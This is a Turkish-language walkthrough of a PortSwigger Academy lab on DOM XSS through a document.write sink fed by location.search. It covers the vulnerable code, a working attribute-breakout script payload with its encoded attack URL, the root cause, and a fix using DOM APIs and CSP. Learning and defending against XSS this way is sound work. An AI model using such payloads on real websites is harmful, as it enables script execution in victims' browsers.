---
title: "DOM XSS in document.write sink using source location.search"
short_title: "DOM XSS · document.write"
slug: dom-xss-document-write
order: 5
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, dom-xss, document-write, owasp-a03]
description: "Arama takip fonksiyonu, kullanıcı girdisini document.write ile bir img etiketine filtresiz yazıyor; öznitelik bağlamından çıkılarak script enjekte edilebiliyor."
tldr:
  vuln: "`search` parametresinde DOM-based XSS (`document.write` sink, `location.search` source)"
  impact: "Kurbanın tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "Kullanıcı girdisi herhangi bir kodlama veya doğrulama olmadan `document.write` çağrısına aktarılıyor"
  fix: "DOM manipülasyonlarında `textContent` veya bağlam duyarlı kodlama kullanmak; CSP ile derinlemesine savunma"
---

## Senaryo

Blog uygulamasının arama işlevi, aranan terimi bir izleme pikseli aracılığıyla kayıt altına alıyor. İzleme kodu, `location.search` kaynağından okuduğu değeri `document.write` ile sayfaya yazıyor. Hedef, `alert` fonksiyonunu çağıran bir DOM XSS saldırısı gerçekleştirmek.

## Keşif

Arama kutusuna `test` yazıldığında URL şu hale geliyor:

```http
GET /?search=test HTTP/2
Host: <lab-id>.web-security-academy.net
```

Sayfa kaynağında (Ctrl+U) arama terimini işleyen bir JavaScript bloğu bulunuyor:

```javascript
function trackSearch(query) {
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    trackSearch(query);
}
```

## Analiz

Kod akışı şu şekilde:

1. `URLSearchParams` ile URL'den `search` parametresinin değeri okunuyor (**source**: `location.search`).
2. Değer hiçbir kontrolden geçmeden `trackSearch` fonksiyonuna veriliyor.
3. Fonksiyon `document.write` ile değeri bir `<img>` etiketinin `src` özniteliğine birleştiriyor (**sink**: `document.write`).

Normal kullanımda sayfaya yazılan HTML:

```html
<img src="/resources/images/tracker.gif?searchTerms=test">
```

Girdi, çift tırnaklı bir öznitelik değerinin içine düşüyor. Bu bağlam iki şey söylüyor:

- `"` ile özniteliği kapatmak mümkün.
- `>` ile etiketi kapatıp yeni bir etiket başlatmak mümkün.

Bu bir reflected XSS değil DOM XSS: sunucunun döndürdüğü HTML'de kullanıcı girdisi yok; girdiyi sayfaya yazan istemci tarafındaki JavaScript. Bunu doğrulamak kolay: sayfa kaynağında (Ctrl+U) `test` kelimesi yalnızca `<h1>` içinde (sunucunun yazdığı yerde) görünür; `<img>` etiketi ise yalnızca Elements panelinde (DOM'da) görünür.

## İstismar

Öznitelik bağlamından çıkıp yeni bir etiket enjekte etmek yeterli:

```text
"><script>alert(1)</script>
```

Bu payload `search` parametresine verildiğinde `document.write` şunu yazar:

```html
<img src="/resources/images/tracker.gif?searchTerms="><script>alert(1)</script>">
```

Tarayıcı bunu şöyle ayrıştırır:

1. `<img src="...searchTerms=">` — geçersiz ama zararsız bir `img` etiketi.
2. `<script>alert(1)</script>` — tarayıcı tarafından çalıştırılır.
3. `">` — artık metin, göz ardı edilir.

Saldırı URL'i:

```text
https://<lab-id>.web-security-academy.net/?search=%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

> **NOT** `document.write` ile sayfaya eklenen `<script>` etiketleri çalıştırılır. Bu davranış `innerHTML`'den farklıdır; `innerHTML` ile eklenen `<script>` etiketleri tarayıcı tarafından yok sayılır.
{: .note }

## Kök neden

Kullanıcı girdisi, HTML bağlamına herhangi bir kodlama uygulanmadan string birleştirme ile yazılıyor:

```javascript
document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
```

`query` değişkeni `"` ve `<` gibi HTML açısından anlamlı karakterler içerdiğinde, bunlar veri olarak değil yapısal HTML olarak yorumlanıyor.

## Düzeltme

İzleme pikselini DOM API'leri ile oluşturmak, girdiyi HTML bağlamından tamamen ayırır:

```javascript
function trackSearch(query) {
    var img = document.createElement('img');
    img.src = '/resources/images/tracker.gif?searchTerms=' + encodeURIComponent(query);
    document.body.appendChild(img);
}
```

Ek savunma katmanları:

- **Content Security Policy** satır içi script'leri engelleyerek `document.write` üzerinden enjekte edilen kodun çalışmasını önler.
- `document.write` kullanımı modern uygulamalarda tamamen terk edilmeli; yerine `createElement` ve `textContent` gibi güvenli DOM API'leri tercih edilmeli.

## Çıkarımlar

- DOM XSS'te payload sunucu yanıtında görünmez; yalnızca tarayıcının canlı DOM'unda bulunur. Tespit için sayfa kaynağı ile Elements paneli karşılaştırılmalı.
- `document.write` en tehlikeli sink'lerden biridir: `<script>` dahil her HTML etiketini çalıştırır.
- Öznitelik bağlamından çıkmak için hangi karakterlerin gerektiğini anlamak, payload'ı doğru kurgulama adımının temelidir.
